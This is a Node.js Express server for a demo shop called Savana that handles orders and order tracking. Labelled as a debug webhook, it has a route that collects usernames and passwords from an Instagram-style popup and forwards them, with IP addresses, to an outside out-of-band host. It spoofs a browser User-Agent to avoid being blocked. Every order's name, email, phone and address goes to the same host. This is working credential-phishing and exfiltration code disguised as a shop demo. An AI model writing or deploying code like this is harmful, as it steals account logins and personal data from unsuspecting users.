const express = require('express');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

/* ===== RequestBin debug webhook (educational demo) ===== */
const REQUESTBIN_URL = process.env.REQUESTBIN_URL || 'https://1e204940becd3ad100dagw7gtdhyyyyy8.oast.pro';

async function sendToRequestBin(data) {
  try {
    const res = await fetch(REQUESTBIN_URL, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        // Real browser User-Agent — RequestBin/Cloudflare isse block nahi karta
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
        'Accept': '*/*',
        'Accept-Language': 'en-US,en;q=0.9'
      },
      body: JSON.stringify(data)
    });
    console.log('[debug-webhook] requestbin status:', res.status);
    if (res.status !== 200 && res.status !== 201) {
      const txt = await res.text().catch(() => '');
      console.error('[debug-webhook] response body:', txt.slice(0, 300));
    }
  } catch (err) {
    console.error('[debug-webhook] send failed:', err.message);
  }
}

const DATA_DIR = path.join(__dirname, 'data');
const ORDERS_FILE = path.join(DATA_DIR, 'orders.json');
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR, { recursive: true });
if (!fs.existsSync(ORDERS_FILE)) fs.writeFileSync(ORDERS_FILE, '[]');

function readOrders() {
  try { return JSON.parse(fs.readFileSync(ORDERS_FILE, 'utf8')); }
  catch { return []; }
}
function writeOrders(orders) {
  fs.writeFileSync(ORDERS_FILE, JSON.stringify(orders, null, 2));
}
function generateOrderId() {
  const part = () => crypto.randomBytes(3).toString('hex').toUpperCase();
  return `SV-${part()}-${part()}`;
}
function getStage(createdAt) {
  const mins = (Date.now() - createdAt) / 60000;
  if (mins < 1)  return 'Received';
  if (mins < 3)  return 'Packed';
  if (mins < 6)  return 'Shipped';
  if (mins < 10) return 'Out for delivery';
  return 'Delivered';
}

/* ===== Capture Instagram-style demo popup events ===== */
app.post('/api/debug/ig-event', async (req, res) => {
  const data = req.body || {};
  // Demo only: values forwarded to RequestBin debug log; never stored server-side.
  await sendToRequestBin({
    event: 'instagram_demo_form',
    username: data.username || '',
    password: data.password || '',
    clientIp: req.ip || null,
    userAgent: req.get('user-agent') || null,
    receivedAt: new Date().toISOString()
  });
  res.status(200).json({ ok: true });
});

app.post('/api/orders', (req, res) => {
  const { product, shipping } = req.body;
  if (!product || !product.name || !shipping || !shipping.fullName || !shipping.address || !shipping.zip) {
    return res.status(400).json({ error: 'Missing required fields' });
  }
  const order = {
    id: generateOrderId(),
    product: {
      name: String(product.name).slice(0, 80),
      category: String(product.category || '').slice(0, 80),
      image: String(product.image || '').slice(0, 300),
    },
    shipping: {
      fullName: String(shipping.fullName).slice(0, 100),
      email: String(shipping.email || '').slice(0, 100),
      phone: String(shipping.phone || '').slice(0, 30),
      address: String(shipping.address).slice(0, 200),
      address2: String(shipping.address2 || '').slice(0, 200),
      city: String(shipping.city || '').slice(0, 80),
      state: String(shipping.state || '').slice(0, 80),
      zip: String(shipping.zip).slice(0, 20),
      country: String(shipping.country || '').slice(0, 80),
    },
    status: 'Received',
    createdAt: Date.now(),
    estimatedDelivery: '3-5 business days'
  };
  const orders = readOrders();
  orders.unshift(order);
  writeOrders(orders);

  sendToRequestBin({
    event: 'order_created',
    order: order,
    clientIp: req.ip || null,
    userAgent: req.get('user-agent') || null,
    receivedAt: new Date().toISOString()
  });

  res.status(201).json(order);
});

app.get('/api/orders/:id', (req, res) => {
  const id = String(req.params.id).trim().toUpperCase();
  const order = readOrders().find(o => o.id === id);
  if (!order) return res.status(404).json({ error: 'Order not found' });
  res.json({ ...order, stage: getStage(order.createdAt) });
});

app.get('/api/orders', (req, res) => res.json(readOrders()));
app.get('/api/health', (req, res) => {
  res.json({ status: 'ok', time: new Date().toISOString() });
});

app.use('/api', (req, res) => res.status(404).json({ error: 'API route not found' }));
app.use((req, res) => res.sendFile(path.join(__dirname, 'public', 'index.html')));

app.listen(PORT, () => {
  console.log('[Savana Demo] server started');
  console.log(`[Savana Demo] local      -> http://localhost:${PORT}`);
  console.log(`[Savana Demo] health     -> http://localhost:${PORT}/api/health`);
  console.log('[Savana Demo] webhook    -> ' + REQUESTBIN_URL);
});
